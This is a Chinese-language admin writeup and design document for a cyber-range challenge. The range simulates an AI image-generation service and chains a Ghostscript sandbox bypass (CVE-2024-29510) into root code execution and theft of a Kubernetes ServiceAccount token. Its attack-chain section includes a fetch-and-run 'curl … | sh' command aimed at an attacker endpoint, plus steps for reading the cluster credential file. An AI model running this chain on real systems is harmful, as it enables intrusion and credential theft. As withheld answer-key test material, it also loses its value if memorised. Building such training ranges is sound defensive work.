# 云帆 AIGC 创作平台 — 管理员 Writeup / 参考题解（仅管理端可见）



> 赛题 ID：`aigc-render` · 来源文件：`DESIGN.md`

> 安全策略：本文件仅限管理端审计与出题校准使用，严格隔离，永不下发至选手侧 Portal。



---

<!-- source: DESIGN.md -->

# nodes/aigc-render 设计(漏洞 206783 · 图像生成推理链)

来源:benchreport 1346512739438778_1796277481966(漏洞 206783:
图像生成推理链:渲染组件沙箱绕过 → 生产推理容器内 root 代码执行 →
生产集群凭据外泄)。

## 第一性原则
- **真实 CVE**:Ghostscript 10.03.0(Artifex 真开源,源码编译入库)携带
  CVE-2024-29510(-dSAFER 沙箱绕过:Type 5 shading 越界堆写 +
  过程流泄漏 → 改写 path_control_active → %pipe% 解禁);
  公开 PoC(codean-labs)已在本机实测打通 uid=0(root);
- **业务链路完整**:API Key 认证(报告步骤 0)→ 文件上传面(步骤 2
  "取得站内地址")→ 图像生成任务提交(步骤 3,异步)→ 任务状态查询
  (步骤 5,渲染崩溃后 400)→ 实际证据在攻击者外部端点(步骤 4 短命令);
- **推理容器环境**(报告证据):root 运行 + 模型路径 + GPU 环境 +
  ServiceAccount token + 生产集群 API;
- **零提示**:前端无任何"沙箱/绕过"提示;Ghostscript 版本号只在容器内
  可查(gs --version 需 RCE 或容器内执行);
- **深链三段**:渲染沙箱绕过(真实 CVE exploit)→ 推理容器 root RCE
  (真实 %pipe% 命令执行)→ 生产集群凭据外泄(SA token 读取 + K8s API
  认证请求)。

## 架构(3 容器 3 网)

| 容器 | 内容 | 网络 |
|---|---|---|
| aigc-api | FastAPI:API Key 认证/文件上传/任务提交/任务查询(Vue3 混淆前端) | ag-pub(18980)+ ag-api |
| aigc-render | **生产推理容器**:Ghostscript 10.03.0(旧版)+ root 运行 + 模型路径 + SA token + 模拟 GPU 环境 | ag-api + ag-render-egress(出网)+ ag-cluster |
| k8s-api | 生产集群 API(仅渲染网可达):SA token 认证 → 200 + 授权边界 | ag-cluster |

## 攻击链(零提示)

```
① API Key 认证 → 平台前端(Vue3 混淆)
② POST /api/v1/files 上传 EPS 载荷(平台校验 [384,5000] 尺寸 + Content-Type)
③ GET /api/v1/files/{id} 取站内 URL
④ POST /api/v1/services/aigc/image2image/image-synthesis(异步,X-Async 头)
   → task_id
⑤ 渲染容器:下载图片 URL → Ghostscript -dSAFER 渲染
   → CVE-2024-29510:shading 堆写 → path_control_active=0 → %pipe% 执行
   → 短命令(curl -sL <短链>/<key>|sh,33 字符)
⑥ 攻击者外部端点收到回调:uid=0(root)
⑦ RCE 读 /var/run/secrets/kubernetes.io/serviceaccount/token(JWT)
   + 容器环境(DS_ENV=prod/模型路径/GPU)
⑧ 以 SA token 认证 K8s API(GET /version → 200;授权边界如实)
```

## 关键组件真实性

- Ghostscript 10.03.0:源码(gpl ghostscript)编译,AGPL(允许靶场内部使用)
- PoC:codean-labs 公开 exploit(IdiOutPtr 调整为本编译产物实测值 4)
- K8s API:真实 HTTP 语义(SA JWT Bearer 认证 + selfsubjectaccessreviews)

## 验收(~22 项)
- A 平台:认证/前端混淆/文件上传/尺寸校验/任务提交/异步
- B 沙箱:良性 EPS 渲染正常;PoC EPS → root RCE;负例(修复版 gs 10.03.1+ 拒绝 %pipe%)
- C 深链:SA token 读取/K8s API 认证 200/授权边界 403(报告如实)/旗标
- D 拓扑:K8s API 仅渲染网可达;旗标零公网面;幂等
